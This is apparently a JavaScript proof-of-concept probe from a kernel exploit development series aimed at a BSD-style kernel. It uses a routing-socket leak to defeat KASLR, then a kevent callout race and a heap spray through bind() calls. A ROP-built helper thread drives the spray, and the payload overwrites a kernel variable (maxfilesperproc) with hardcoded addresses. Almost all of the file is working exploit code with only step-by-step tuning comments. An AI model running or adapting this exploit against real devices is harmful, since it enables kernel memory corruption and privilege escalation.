// probe547 — probe546 + helper completion signal + 2 ms settle.
//
// probe546 returned helper=0/rel=1 but post=0. rel=1 only proves the main's
// write() succeeded (a socketpair write buffers with no reader), NOT that the
// helper ran. Also, if the -15 callout fire latency is ~2 ms (probe532 only
// bounds it to <=3 ms), a 0.5 ms settle means EV_DELETE cancels the callout
// before it enqueues a task -> no stale task. This probe fixes both:
//   * the helper writes byte 0x37 to svW after its 200 binds; the main reads svR
//     (MSG_DONTWAIT) after the hold. sb=0x37 = helper completed; sb=0x42 = it
//     never consumed the release byte (didn't run); sb=0x00 = it read the
//     release but faulted before the signal (arm/delete/bind fault).
//   * settle 2 ms so the timer definitely fires before the delete.
//
// probe544/545 established: the RTM slide leaks, the -12 hold is acquired
// (blk=1), all victims delete (del=0), the bind carrier runs without panic, but
// 32 binds never produce the maxfilesperproc write. The allocator model
// (subagent_evfilt_single_kevent.md) says a free appends to per-CPU cache[0]
// (~23 deep) while malloc pops the stock bucket cache[1] (~125 deep) first;
// only 7-item dumps bridge them, and only if cache[1] has room. 32 binds can be
// wholly satisfied from cache[1] and never touch the freed victim hooks.
//
// Fix (also the taskq_hold §4.2 design, never actually run): one helper thread
// does the WHOLE free+spray on its own CPU:
//   read(svR)               <- blocks until the main thread holds the worker
//   kevent(kqVh, vicCh,48)  <- arm 48 past-due EV_DISABLE victims
//   nanosleep(500us)        <- callouts fire + enqueue (worker is held)
//   kevent(kqVh, delCh,48)  <- EV_DELETE frees all 48 hooks
//   bind(bsockh, sa,120) x200  <- exhaust cache[1], then pop cache[0] victims
//   park
// Main thread: zeroPage -> headBlock (acquire hold) -> write(svW) ->
// nanosleep(12ms) -> poll(0x401). The 200 binds are on the helper's own CPU, so
// delete and bind share that CPU's zone-128 buckets.
//
// Payload (task at hook+0x48): +0x48=0, +0x50=0x100, +0x58=THUNK+slide,
// +0x60=maxfilesperproc+slide. Oracle: poll(0x401) -> -1/EINVAL on a write.
const SYS = {
  mmap: 477, open: 5, read: 3, write: 4, socketpair: 135, socket: 97,
  setsockopt: 105, recvfrom: 29, nanosleep: 240, kqueue: 362, kevent: 363,
  poll: 209, bind: 104, close: 6,
};
const N12 = 0x4000;             // 16384 -12 nodes (~3.6 ms; 16 KiB wire cap)
const CHUNK = 128;              // per arming round
const NCHUNK = N12 / CHUNK;     // 128
const KV = 48;                  // victims for the helper
const NB = 200;                 // bind spray in the helper
const SA_LEN = 120;
const BIG = 0x401;
const LOW = [0x10000000, 0x20000000, 0x30000000];
const MAP_FIXED_EXCL = 0x5012;
const F12 = 0x0001fff4;         // EV_ADD | filter -12
const F15V = 0x0019fff1;        // EV_ADD|EV_ONESHOT|EV_DISABLE | -15
const F15D = 0x0002fff1;        // EV_DELETE | -15
const THUNK0 = 0xffffffff80472868n;
const MAXF0 = 0xffffffff83b60428n;
const SCG = 0xffffffff83b5c310n, RET180 = 0xffffffff80d08650n;

let headCh = 0, bulkCh = 0, vicCh = 0, delCh = 0, rtmMsg = 0, opt = 0;
let sleep50 = 0, pfds = 0, sa = 0, ff = 0, sv = 0, ev = 0, gobuf = 0, sigbuf = 0;
let zv = 0, np = 0, ts = 0, tsPast = 0, tsZero = 0, settleH = 0, sleep12 = 0, sleep200 = 0, parkTs = 0;
let P = -1, zeroFd = -1, svR = -1, svW = -1, rtmFd = -1, bsockh = -1;
let kqS = -1, kqP = -1, kqVh = -1, pipeR = -1, pipeW = -1;
let slide = 0n, leakOk = 0, param = 0;
let basePoll = -2, baseEr = -1, thr = -2;
let zeroRet = -2, blk = -2, rel = -2, afterHold = -2, sig = -2, postPoll = -2, postEr = -1;
let late1 = -2, late1e = -1, late2 = -2, late2e = -1;

function fill12(base, count, ident0) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, F12); write32(b + 0xc, 1);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function fillVic() {
  for (let i = 0; i < KV; i++) {
    const b = vicCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15V); write32(b + 0xc, 0);
    write64(b + 0x10, BigInt(tsPast)); write64(b + 0x18, 0n);
  }
}
function fillDel() {
  for (let i = 0; i < KV; i++) {
    const b = delCh + i * 0x20;
    write64(b, BigInt(0x7000 + i));
    write32(b + 8, F15D); write32(b + 0xc, 0);
    write64(b + 0x10, 0n); write64(b + 0x18, 0n);
  }
}
function buildPfds() {
  for (let i = 0; i < BIG; i++) { write32(pfds + i * 8, 0xffffffff); write32(pfds + i * 8 + 4, 0); }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(rtmMsg + i, 0);
  write16(rtmMsg + 0, 0x1f0); write8(rtmMsg + 2, 5); write8(rtmMsg + 3, 4);
  write32(rtmMsg + 12, 0x41); write32(rtmMsg + 20, 0x1234);
  write8(rtmMsg + 0x98, 0x58); write8(rtmMsg + 0x99, 2);
  write32(rtmMsg + 0x9c, 0x0100007f);
  write8(rtmMsg + 0xf0, 0xff); write8(rtmMsg + 0xf1, 28);
}
function buildSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x48, 0n);
  write16(sa + 0x50, 0x100);
  write64(sa + 0x58, THUNK0 + slide);
  write64(sa + 0x60, MAXF0 + slide);
}
function makeThread(t, stSize, body) {
  const st = malloc(stSize);
  const p = malloc(0x68);
  const tl = malloc(0x40), ct = malloc(8), pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(p + 0x00, t.pop_rax);
  write64(p + 0x10, st);
  write64(p + 0x18, 0x400);
  write64(p + 0x20, tl);
  write64(p + 0x30, ct);
  write64(p + 0x38, pt);
  return p;
}
function poc_prepare() {
  headCh = malloc(0x20);
  bulkCh = malloc(CHUNK * 0x20);
  vicCh = malloc(KV * 0x20);
  delCh = malloc(KV * 0x20);
  rtmMsg = malloc(0x1400);
  opt = malloc(16); write32(opt, 5);
  sleep50 = malloc(16); write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  pfds = malloc(BIG * 8);
  sa = malloc(SA_LEN);
  ff = malloc(0x1000);
  sv = malloc(8); ev = malloc(0x40);
  gobuf = malloc(8); write8(gobuf, 0x42); sigbuf = malloc(8); write8(sigbuf, 0x00);
  ts = malloc(16); write64(ts, 2n); write64(ts + 8, 0n);
  tsPast = malloc(16); write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);
  tsZero = malloc(16); write64(tsZero, 0n); write64(tsZero + 8, 0n);
  settleH = malloc(16); write64(settleH, 0n); write64(settleH + 8, 2000000n);   // 2 ms
  sleep12 = malloc(16); write64(sleep12, 0n); write64(sleep12 + 8, 12000000n);  // 12 ms
  sleep200 = malloc(16); write64(sleep200, 0n); write64(sleep200 + 8, 200000000n);
  parkTs = malloc(16); write64(parkTs, 100n); write64(parkTs + 8, 0n);
  for (let i = 0; i < 0x1000; i++) write8(ff + i, 0xff);
  const z = '/dev/zero'; zv = malloc(z.length + 1);
  for (let i = 0; i < z.length; i++) write8(zv + i, z.charCodeAt(i));
  write8(zv + z.length, 0);
  const n = '/dev/null'; np = malloc(n.length + 1);
  for (let i = 0; i < n.length; i++) write8(np + i, n.charCodeAt(i));
  write8(np + n.length, 0);
  globalThis.POC_ROUNDS = NCHUNK + 4;   // 0..131: helper in R2, final at 129
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const call = (rax, args, tag) => ({ rax, address: t.syscall_wrapper, args, tag });
  if (R === 0) return [
    call(SYS.mmap, [LOW[0], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP0'),
    call(SYS.mmap, [LOW[1], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP1'),
    call(SYS.mmap, [LOW[2], 0x10000, 3, MAP_FIXED_EXCL, -1, 0], 'mapP2'),
    call(SYS.open, [np, 0, 0], 'null'),
    call(SYS.open, [zv, 0, 0], 'zero'),
    call(SYS.socketpair, [1, 1, 0, sv], 'sp'),
    call(SYS.kqueue, [], 'kqS'),
    call(SYS.kqueue, [], 'kqP'),
    call(SYS.kqueue, [], 'kqVh'),
    call(SYS.socket, [17, 3, 0], 'rtm'),
    call(SYS.socket, [2, 2, 0], 'bsock'),
    ER,
  ];
  if (R === 1) {
    if (P < 0) return [ER];
    writeRtmMsg();
    fill12(headCh, 1, P);
    fill12(bulkCh, CHUNK, P);
    buildPfds();
    return [
      call(SYS.setsockopt, [rtmFd, 0xffff, 0x20, opt, 16], 'rtmsopt'),
      call(SYS.write, [rtmFd, rtmMsg, 0x1f0], 'rtmwrite'),
      ER,
      call(SYS.nanosleep, [sleep50, 0], 'rtmsleep'),
      call(SYS.recvfrom, [rtmFd, rtmMsg + 0x400, 0x1000, 0x80, 0, 0], 'rtmrecv'),
      ER,
      call(SYS.close, [rtmFd], 'rtmclose'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW0'),
      call(SYS.read, [svR, P + 0x0, 0x1000], 'fillR0'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW1'),
      call(SYS.read, [svR, P + 0x1000, 0x1000], 'fillR1'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW2'),
      call(SYS.read, [svR, P + 0x2000, 0x1000], 'fillR2'),
      call(SYS.write, [svW, ff, 0x1000], 'fillW3'),
      call(SYS.read, [svR, P + 0x3000, 0x1000], 'fillR3'),
      call(SYS.kevent, [kqS, headCh, 1, 0, 0, 0], 'armHead'),
      call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm0'),
      call(SYS.poll, [pfds, BIG, 0], 'basePoll'),
      ER,
    ];
  }
  if (R === 2) {
    buildSa(); fillVic(); fillDel();
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (!param) {
      param = makeThread(t, 0x7000, (hb, hH) => {
        const p3 = (rax, a, b, c) => {
          hb.push(t.pop_rax); hb.push(rax);
          hb.push(t.pop_rdi); hb.push(a);
          hb.push(t.pop_rsi); hb.push(b);
          hb.push(t.pop_rdx); hb.push(c);
          hb.push(t.syscall_wrapper);
        };
        const p6 = (rax, a, b, c, d, e, f) => {
          hb.push(t.pop_rax); hb.push(rax);
          hb.push(t.pop_rdi); hb.push(a);
          hb.push(t.pop_rsi); hb.push(b);
          hb.push(t.pop_rdx); hb.push(c);
          hb.push(t.pop_rcx); hb.push(d);
          hb.push(t.pop_r8); hb.push(e);
          hb.push(t.pop_r9); hb.push(f);
          hb.push(t.syscall_wrapper);
        };
        const p2 = (rax, a, b) => {
          hb.push(t.pop_rax); hb.push(rax);
          hb.push(t.pop_rdi); hb.push(a);
          hb.push(t.pop_rsi); hb.push(b);
          hb.push(t.syscall_wrapper);
        };
        p3(SYS.read, pipeR, gobuf, 1);                 // block until main holds
        p6(SYS.kevent, kqVh, vicCh, KV, 0, 0, 0);      // arm 48 victims
        p2(SYS.nanosleep, settleH, 0);                 // 500 us: fire+enqueue
        p6(SYS.kevent, kqVh, delCh, KV, 0, 0, 0);      // delete 48 (free hooks)
        for (let i = 0; i < NB; i++) p3(SYS.bind, bsockh, sa, SA_LEN); // x200
        p3(SYS.write, svW, sigbuf, 1);                 // completion signal
        const loop = hb.length;
        p2(SYS.nanosleep, parkTs, 0);                  // park
        hb.push(t.pop_rsp); hb.push(hH + loop * 8);
      });
    }
    fill12(bulkCh, CHUNK, P + 1 * CHUNK);
    return [
      { address: thrNew, args: [param, 0x68], tag: 'helper' },
      call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm1'),
      ER,
    ];
  }
  if (R >= 3 && R <= NCHUNK) {
    const c = R - 1;
    fill12(bulkCh, CHUNK, P + c * CHUNK);
    return [call(SYS.kevent, [kqP, bulkCh, CHUNK, 0, 0, 0], 'arm' + c), ER];
  }
  if (R === NCHUNK + 1) {
    if (!leakOk) return [ER];
    return [
      call(SYS.read, [zeroFd, P, N12], 'zeroPage'),
      call(SYS.kevent, [kqS, 0, 0, ev, 1, ts], 'headBlock'),
      call(SYS.write, [pipeW, gobuf, 1], 'release'),
      call(SYS.nanosleep, [sleep12, 0], 'afterHold'),
      call(SYS.recvfrom, [svR, sigbuf, 1, 0x80, 0, 0], 'sig'),
      call(SYS.poll, [pfds, BIG, 0], 'postPoll'),
      ER,
    ];
  }
  if (R === NCHUNK + 2) return [
    call(SYS.nanosleep, [sleep200, 0], 'sleep200'),
    call(SYS.poll, [pfds, BIG, 0], 'late1'),
    ER,
  ];
  return [call(SYS.poll, [pfds, BIG, 0], 'late2'), ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => {
    try {
      const x = BigInt.asUintN(64, p);
      if (x < 0x800000000n || x >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(x), 4, 'e'), 0);
    } catch (e) { return -1; }
  };
  const u32 = (a) => { try { return read_uint32(read_memory(a, 4, 'r'), 0); } catch (e) { return -1; } };
  if (R === 0) {
    P = -1;
    for (let i = 0; i < 3; i++) if (num(v[1 + i]) === LOW[i]) { P = LOW[i]; break; }
    zeroFd = num(v[5]);
    svR = u32(sv); svW = u32(sv + 4);
    kqS = num(v[7]); kqP = num(v[8]); kqVh = num(v[9]); rtmFd = num(v[10]); bsockh = num(v[11]);
    pipeR = svR; pipeW = svW;   // reuse socketpair for the helper release
    beacon('P547R', `P=${P}|zero=${zeroFd}|sp=${svR},${svW}|kq=${kqS},${kqP},${kqVh}|rtm=${rtmFd}|bsock=${bsockh}|pipe=${pipeR},${pipeW}`);
    return false;
  }
  if (R === 1) {
    const recv = num(v[5]);
    try {
      const a = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(rtmMsg + 0x400 + 0x180));
      const s1 = a - SCG, s2 = b - RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { slide = s1; leakOk = 1; }
    } catch (e) {}
    basePoll = num(v[18]); baseEr = errnoAt(v[19]);
    beacon('P547L', `recv=${recv}|slide=0x${slide.toString(16)}|ok=${leakOk}|base=${basePoll}/${baseEr}`);
    return false;
  }
  if (R === 2) { thr = num(v[1]); beacon('P547T', `helper=${thr}|NB=${NB}|slide=0x${slide.toString(16)}`); return false; }
  if (R >= 3 && R <= NCHUNK - 1) return false;
  if (R === NCHUNK) { beacon('P547B', `armLast=${num(v[1])}|chunks=${NCHUNK}|slide=0x${slide.toString(16)}`); return false; }
  if (R === NCHUNK + 1) {
    if (!leakOk) { beacon('P547NO', `leak=${leakOk}`); return false; }
    zeroRet = num(v[1]); blk = num(v[2]); rel = num(v[3]); afterHold = num(v[4]); sig = num(v[5]); postPoll = num(v[6]); postEr = errnoAt(v[7]);
    let sb = -1; try { sb = read_memory(sigbuf, 1, 'b')[0]; } catch (e) {}
    beacon('P547A', `zero=${zeroRet}|blk=${blk}|rel=${rel}|sig=${sig}|sb=0x${(sb>>>0).toString(16)}|post=${postPoll}/${postEr}|slide=0x${slide.toString(16)}`);
    return false;
  }
  if (R === NCHUNK + 2) { late1 = num(v[2]); late1e = errnoAt(v[3]); beacon('P547P1', `late1=${late1}/${late1e}`); return false; }
  late2 = num(v[1]); late2e = errnoAt(v[2]);
  beacon('P547', `base=0/0|post=${postPoll}/${postEr}|late1=${late1}/${late1e}|late2=${late2}/${late2e}|slide=0x${slide.toString(16)}`);
  return false;
}
function poc_finish() {}
